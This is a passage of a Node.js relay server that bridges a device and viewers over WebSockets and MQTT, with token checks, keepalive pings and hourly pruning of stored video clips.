  if (mqttPingTimer) { clearInterval(mqttPingTimer); mqttPingTimer = null; }
  if (mqttSubTimer) { clearTimeout(mqttSubTimer); mqttSubTimer = null; }
  if (mqttConnectTimer) { clearTimeout(mqttConnectTimer); mqttConnectTimer = null; }
  mqttRx = Buffer.alloc(0);
  if (mqttWs) {
    const ws = mqttWs;
    mqttWs = null;
    try { ws.removeAllListeners(); ws.close(); } catch {}
  }
  if (reconnect) mqttScheduleReconnect();
  else mqttStopped = true;
}
function mqttConnect() {
  if (MQTT_DISABLED || mqttStopped || mqttConnecting || mqttWs) return;
  mqttConnecting = true;
  let ws;
  try {
    ws = new WebSocket(MQTT_URL, ['mqtt']);
  } catch {
    mqttConnecting = false;
    mqttScheduleReconnect();
    return;
  }
  mqttWs = ws;
  mqttConnectTimer = setTimeout(() => {
    if (mqttWs === ws && !mqttReady) mqttTeardown(true);
  }, 15000);
  ws.on('open', () => {
    if (mqttWs !== ws) return;
    mqttConnecting = false;
    if (mqttConnectTimer) { clearTimeout(mqttConnectTimer); mqttConnectTimer = null; }
    const body = Buffer.concat([
      mqttStr('MQTT'), Buffer.from([4, 0x02, 0, 60]),
      mqttStr('l360node' + crypto.randomBytes(4).toString('hex'))
    ]);
    if (!mqttSend(mqttFrame(1, 0, body))) { mqttTeardown(true); return; }
    mqttPingTimer = setInterval(() => {
      if (!mqttSend(mqttFrame(12, 0, Buffer.alloc(0)))) mqttTeardown(true);
    }, 25000);
  });
  ws.on('message', (data) => {
    if (mqttWs !== ws) return;
    const b = Buffer.isBuffer(data) ? data : Buffer.from(data);
    mqttRx = Buffer.concat([mqttRx, b]);
    mqttParse();
  });
  ws.on('error', () => {});
  ws.on('close', () => {
    if (mqttWs === ws) mqttTeardown(true);
  });
}
function mqttParse() {
  while (mqttRx.length >= 2) {
    let mult = 1, len = 0, idx = 1, used = 0, done = false;
    while (idx < mqttRx.length && used < 4) {
      const b = mqttRx[idx++];
      used++;
      len += (b & 127) * mult;
      if ((b & 128) === 0) { done = true; break; }
      mult *= 128;
    }
    if (!done) return;
    if (len < 0 || len > 64 * 1024 * 1024) { mqttRx = Buffer.alloc(0); return; }
    const total = idx + len;
    if (mqttRx.length < total) return;
    const packet = mqttRx.subarray(0, total);
    mqttRx = mqttRx.subarray(total);
    mqttPacket(packet);
    if (!mqttWs) return;
  }
}
function mqttPacket(packet) {
  if (packet.length < 2) return;
  const type = packet[0] >> 4;
  const qos = (packet[0] >> 1) & 3;
  let i = 1, mult = 1, len = 0;
  while (i < packet.length) {
    const b = packet[i++];
    len += (b & 127) * mult;
    if ((b & 128) === 0) break;
    mult *= 128;
  }
  const body = packet.subarray(i, i + len);
  if (type === 2) {
    if (body.length < 2 || body[1] !== 0) { mqttTeardown(true); return; }
    if (!mqttAwaitingSub && !mqttReady) {
      mqttAwaitingSub = true;
      const sub = Buffer.concat([
        Buffer.from([0, 1]), mqttStr(MQTT_UP), Buffer.from([1]),
        mqttStr(MQTT_BIN), Buffer.from([0])
      ]);
      if (!mqttSend(mqttFrame(8, 2, sub))) { mqttTeardown(true); return; }
      mqttSubTimer = setTimeout(() => {
        if (mqttAwaitingSub) mqttTeardown(true);
      }, 10000);
    }
    return;
  }
  if (type === 9) {
    if (mqttReady || !mqttAwaitingSub) return;
    if (body.length < 3) { mqttTeardown(true); return; }
    for (let j = 2; j < body.length; j++) {
      if (body[j] === 0x80) { mqttTeardown(true); return; }
    }
    if (mqttSubTimer) { clearTimeout(mqttSubTimer); mqttSubTimer = null; }
    mqttAwaitingSub = false;
    mqttReady = true;
    mqttBackoff = 3;
    mqttFlushDownQueue();
    return;
  }
  if (type === 3) {
    if (body.length < 2) return;
    const tl = body.readUInt16BE(0);
    if (body.length < 2 + tl) return;
    const topic = body.toString('utf8', 2, 2 + tl);
    let off = 2 + tl;
    if (qos > 0) {
      if (body.length < off + 2) return;
      const pid = body.readUInt16BE(off);
      off += 2;
      if (qos === 1) mqttSend(mqttFrame(4, 0, Buffer.from([pid >> 8, pid & 255])));
    }
    const payload = body.subarray(off);
    if (topic === MQTT_UP) {
      const r = dec(payload.toString('utf8'));
      if (r) processDeviceMessage(r.json);
    } else if (topic === MQTT_BIN) {
      const bin = decBin(payload);
      if (bin) viewers.forEach(v => v.readyState === 1 && v.send(bin));
    }
  }
}

const alive = new WeakMap();
let mqttConnections = 0;
let mqttUnauthed = 0;

wss.on('connection', (ws, req) => {
  const reqUrl = new URL(req.url || '/', 'http://x');
  if (reqUrl.pathname === '/mqtt') {
    const hasToken = reqUrl.searchParams.has('token');
    const hasT = reqUrl.searchParams.has('t');
    const qTok = hasToken ? reqUrl.searchParams.get('token') : (hasT ? reqUrl.searchParams.get('t') : null);
    const hdr = req.headers?.authorization;
    const mqttTok = qTok !== null ? qTok : (hdr !== undefined && hdr !== '' ? bearer(req) : null);
    const mqttTokenPresent = mqttTok !== null;
    const mqttAuthed = mqttTokenPresent &&
      (constEq(mqttTok, DEVICE) || constEq(mqttTok, VIEWER) || constEq(mqttTok, CONTROL));
    if (mqttTokenPresent && !mqttAuthed) {
      ws.send(JSON.stringify({ type: 'status', online: false, note: 'bad token' }));
      return ws.close(4001, 'bad token');
    }
    if (mqttConnections >= 8) return ws.close(4001, 'too many mqtt connections');
    mqttConnections++;
    if (!mqttAuthed) mqttUnauthed++;
    ws.on('close', () => {
      mqttConnections = Math.max(0, mqttConnections - 1);
      if (!mqttAuthed) mqttUnauthed = Math.max(0, mqttUnauthed - 1);
    });
    return;
  }
  const qs = reqUrl.searchParams;
  const tok = qs.get('token') || qs.get('t') || bearer(req);
  const isDevice = constEq(tok, DEVICE);
  const canControl = isDevice || constEq(tok, CONTROL);
  if (!isDevice && !constEq(tok, VIEWER) && !constEq(tok, CONTROL)) {
    ws.send(JSON.stringify({ type: 'status', online: false, note: 'bad token' }));
    return ws.close(4001, 'bad token');
  }

  alive.set(ws, true);
  ws.on('pong', () => alive.set(ws, true));

  if (isDevice) {
    if (device && device.readyState === 1) { try { device.close(4000, 'superseded'); } catch {} }
    device = ws; online(true);
    console.log('device connected');
    const bools = {}, scalars = {};
    for (const [k, v] of Object.entries(state.settings)) {
      if (typeof v === 'boolean') bools[k] = v; else scalars[k] = v;
    }
    ws.send(enc({ type: 'settings', values: bools, ...scalars, sync: true }));
    ws.on('close', () => { if (device === ws) { device = null; online(false); console.log('device gone'); } });
  } else {
    viewers.add(ws);
    ws.on('close', () => viewers.delete(ws));
    ws.send(JSON.stringify({ type: 'snapshot', ...snapshotState() }));
    ws.send(JSON.stringify({ type: 'relayStatus', state: 'up' }));
  }

  ws.on('message', (data, isBinary) => {
    if (isDevice) {
      if (device !== ws) return;
      if (isBinary) {
        const plain = decBin(data);
        if (plain) viewers.forEach(v => v.readyState === 1 && v.send(plain));
        return;
      }
      const r = dec(data.toString());
      if (!r) return;
      processDeviceMessage(r.json);
      return;
    }
    if (!canControl) return;
    let m; try { m = JSON.parse(data.toString()); } catch { return; }
    if (m.type === 'settings') {
      Object.assign(state.settings, m.values || {});
      for (const [k, v] of Object.entries(m)) if (k !== 'type' && k !== 'values' && k !== 'proto' && k !== 'dev' && k !== 'id') state.settings[k] = v;
      saveDown();
    }
    if (!deliverDown(m)) ws.send(JSON.stringify({ type: 'status', online: false, note: 'no device connected' }));
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(m)));
  });
});

setInterval(() => {
  wss.clients.forEach(ws => {
    if (alive.get(ws) === false) return ws.terminate();
    alive.set(ws, false);
    try { ws.ping(); } catch { ws.terminate(); }
  });
}, 20000);

const sweepClips = () => {
  const rawDays = Number(state.settings.clipRetentionDays);
  const days = Number.isFinite(rawDays) ? Math.min(90, Math.max(1, rawDays)) : 90;
  const cut = Date.now() - days * 86400000;
  const rawCap = Number(state.settings.clipCapMB);
  const capMB = Number.isFinite(rawCap) ? Math.min(4000, Math.max(50, rawCap)) : 500;
  const cap = capMB * 1024 * 1024;
  const removed = new Set();
  const files = [];
  for (const f of (() => { try { return fs.readdirSync(CLIP_DIR); } catch { return []; } })()) {
    const p = path.join(CLIP_DIR, f);
    let st; try { st = fs.statSync(p); } catch { continue; }
    if (!st.isFile()) continue;
    if (st.mtimeMs < cut) {
      try { fs.unlinkSync(p); removed.add(f); } catch {}
      continue;
    }
    files.push({ f, p, size: st.size, mtime: st.mtimeMs });
  }
  files.sort((a, b) => a.mtime - b.mtime);
  let total = files.reduce((n, x) => n + x.size, 0);
  for (const x of files) {
    if (total <= cap) break;
    total -= x.size;
    try { fs.unlinkSync(x.p); removed.add(x.f); } catch {}
  }
  state.clips = state.clips.filter(c => c.at > cut && !removed.has(c.name));
  bumpSave();
};
sweepClips();
setInterval(sweepClips, 3600000);

const shutdown = () => { mqttTeardown(false); flushSave(); saveDown(); process.exit(0); };
process.on('SIGINT', shutdown);
process.on('SIGTERM', shutdown);

const listen = (attempt = 0) => {
  server.once('error', (e) => {
    if (e.code === 'EADDRINUSE' && attempt < 12) {
      const wait = Math.min(5000 * (attempt + 1), 60000);
      console.log(`port ${PORT} busy, retry ${attempt + 1} in ${wait}ms`);
      setTimeout(() => listen(attempt + 1), wait);
      return;
    }
    console.error('listen failed:', e.message);
    process.exit(1);
  });
  server.listen(PORT, HOST, () =>
    console.log(`relay on ${HOST}:${PORT}  device=${DEVICE.slice(0, 8)}…  viewer=${VIEWER.slice(0, 8)}…`));
};
mqttConnect();
listen();
